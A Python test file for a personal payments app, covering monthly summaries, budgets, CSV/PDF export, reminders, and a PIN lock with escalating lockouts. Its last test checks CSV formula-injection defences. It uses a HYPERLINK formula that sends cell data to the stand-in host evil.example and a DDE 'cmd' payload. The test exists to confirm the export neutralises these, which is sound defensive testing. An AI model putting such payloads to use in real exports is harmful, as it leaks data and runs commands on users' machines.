import csv
import io
from datetime import datetime
from decimal import Decimal

from emergerpay.core.export import export_csv, export_pdf
from emergerpay.core.insights import budget_alerts, month_bounds, monthly_summary, shift_month
from emergerpay.core.reminders import due_reminders
from emergerpay.core.security import AppLock
from tests.conftest import FIXED_QR
from tests.test_service import pay

import pytest


def test_month_helpers():
    assert shift_month("2026-01", -1) == "2025-12"
    assert shift_month("2026-12", 1) == "2027-01"
    assert month_bounds("2026-12") == (datetime(2026, 12, 1), datetime(2027, 1, 1))


def test_monthly_summary_and_budget(svc, db, clock):
    food = db.find_category("Food & Dining")
    i1, _ = pay(svc, amount="100")
    svc.categorize(i1.payment.id, food.id)
    i2, _ = pay(svc, qr=FIXED_QR)
    i3, _ = pay(svc, amount="50", resp="Status=FAILURE")
    i4, _ = pay(svc, amount="30")
    svc.categorize(i4.payment.id, db.find_category("Business").id)
    i5, _ = pay(svc, amount="1000")
    svc.mark_refunded(i5.payment.id)

    db.set_budget(food.id, "2026-12", Decimal("120"))
    s = monthly_summary(db, "2026-12")
    assert s.total == Decimal("379.50") and s.count == 3
    assert s.business_total == Decimal("30.00") and s.uncategorized_count == 1
    assert s.by_category[0].name == "Uncategorized" and s.by_category[0].amount == Decimal("249.50")
    assert abs(sum(t.share for t in s.by_category) - 1) < 1e-9
    assert s.top_payees[0].name == "Big Store"
    assert s.budgets[0].level == "warn"
    assert "83%" in budget_alerts(db, "2026-12", food.id)[0]
    i6, _ = pay(svc, amount="40")
    svc.categorize(i6.payment.id, food.id)
    assert "exceeded" in budget_alerts(db, "2026-12", food.id)[0]


def test_export_csv_pdf(svc, db, tmp_path):
    i1, _ = pay(svc, amount="1234.5")
    svc.categorize(i1.payment.id, db.find_category("Shopping").id, tags=["gift", "diwali"])
    text = export_csv(db, datetime(2026, 12, 1), datetime(2027, 1, 1), tmp_path / "x.csv")
    rows = list(csv.reader(io.StringIO(text)))
    assert rows[0][0] == "Date" and rows[1][4] == "1234.50" and rows[1][6] == "Shopping"
    assert rows[1][9] == "diwali;gift"
    pdf = export_pdf(db, datetime(2026, 12, 1), datetime(2027, 1, 1), tmp_path / "x.pdf")
    assert pdf.read_bytes()[:4] == b"%PDF"


def test_reminders(svc, db, clock):
    pay(svc)                 # uncategorized
    pay(svc, resp=None)      # pending
    keys = {r.key.split("-")[0] for r in due_reminders(svc)}
    assert keys == {"uncategorized", "pending"}
    db.set_setting("reminder_enabled", "0")
    assert {r.key.split("-")[0] for r in due_reminders(svc)} == {"pending"}


def test_app_lock(db):
    t = [1000.0]
    lock = AppLock(db, clock=lambda: t[0])
    assert lock.verify("anything")  # disabled
    for bad in ("123", "abcd", "1111", "1234"):
        with pytest.raises(ValueError):
            lock.set_pin(bad)
    lock.set_pin("4826")
    assert lock.enabled and lock.verify("4826") and not lock.verify("0000")
    for _ in range(4):
        lock.verify("0000")
    assert lock.locked_out_for() > 0 and not lock.verify("4826")
    t[0] += 31
    assert lock.verify("4826")
    assert "4826" not in str(db.get_setting("lock_hash"))


def test_export_pdf_pillow_fallback(svc, db, tmp_path):
    from emergerpay.core.export import _export_pdf_pillow

    for i in range(40):  # forces a second page
        pay(svc, amount=str(10 + i))
    pdf = _export_pdf_pillow(db, datetime(2026, 12, 1), datetime(2027, 1, 1), tmp_path / "p.pdf")
    data = pdf.read_bytes()
    assert data[:4] == b"%PDF" and b"/Count 2" in data


def test_lock_pin_length_and_partial_entries(db):
    lock = AppLock(db, clock=lambda: 1000.0)
    lock.set_pin("482613")
    assert lock.pin_length == 6
    assert not lock.matches("4826") and lock.matches("482613")
    assert db.get_setting("lock_failures") == "0"     # matches() never counts failures
    db.set_setting("lock_len", None)                  # PIN set by an older version
    assert lock.pin_length == 0
    assert lock.verify("482613") and lock.pin_length == 6


def test_next_alarms_are_in_the_future(svc, db, clock):
    from emergerpay.core.reminders import UNCATEGORIZED_ALARM_ID, next_alarms

    pay(svc)                 # uncategorized
    i2, _ = pay(svc, resp=None)
    clock.t = clock.t.replace(hour=22)   # after the 21:00 daily slot
    alarms = {a.id: a for a in next_alarms(svc)}
    assert alarms[UNCATEGORIZED_ALARM_ID].when.day == clock.t.day + 1
    assert alarms[UNCATEGORIZED_ALARM_ID].when.hour == 21
    pending = alarms[1000 + i2.payment.id]
    assert pending.when > clock.t


def test_keypad_keeps_leading_zero_for_pins_only():
    from emergerpay.ui.keys import keypad_append

    def typed(keys, **kw):
        v = ""
        for k in keys:
            v = keypad_append(v, k, **kw)
        return v

    assert typed("042613", decimals=False, max_len=6) == "042613"
    assert typed("0426139", decimals=False, max_len=6) == "042613"
    assert typed("007.5") == "7.5"
    assert typed("12.345") == "12.34"
    assert typed("1..2<") == "1."


def test_lockout_grows_with_repeated_failures(db):
    t = [1000.0]
    lock = AppLock(db, clock=lambda: t[0])
    lock.set_pin("482613")
    waits = []
    for _ in range(3):
        for _ in range(5):
            lock.verify("000000")
        waits.append(lock.locked_out_for())
        t[0] += waits[-1] + 1
    assert waits == [30, 120, 600]
    assert lock.verify("482613")                     # correct PIN resets the escalation
    for _ in range(5):
        lock.verify("000000")
    assert lock.locked_out_for() == 30


def test_csv_never_holds_a_formula(svc, db, tmp_path):
    """Security 0.0.6: text from shared receipts can't run as a spreadsheet formula."""
    from emergerpay.core.export import csv_safe

    when = datetime(2026, 12, 10, 10, 0)
    svc.record_receipt("250", '=HYPERLINK("https://evil.example/?d="&A1,"Click")', "x@okaxis",
                       "634512340001", when, note="+cmd|' /C calc'!A0")
    svc.record_cash("60", reason="-50 refund", paid_to="@SUM(1+1)", when=when)
    text = export_csv(db, datetime(2026, 12, 1), datetime(2027, 1, 1), tmp_path / "x.csv")
    rows = list(csv.reader(io.StringIO(text)))[1:]
    cells = [c for r in rows for i, c in enumerate(r) if i != 4]
    assert not any(c.lstrip(" ").startswith(("=", "+", "-", "@")) for c in cells), cells
    assert any(c.startswith("'=HYPERLINK") for c in cells)
    assert {r[4] for r in rows} == {"250.00", "60.00"}                  # amounts stay plain numbers
    assert csv_safe("Raju Tea Stall") == "Raju Tea Stall" and csv_safe(" =1") == "' =1"
    assert csv_safe("\uff1d1+1").startswith("'")                         # full-width = too
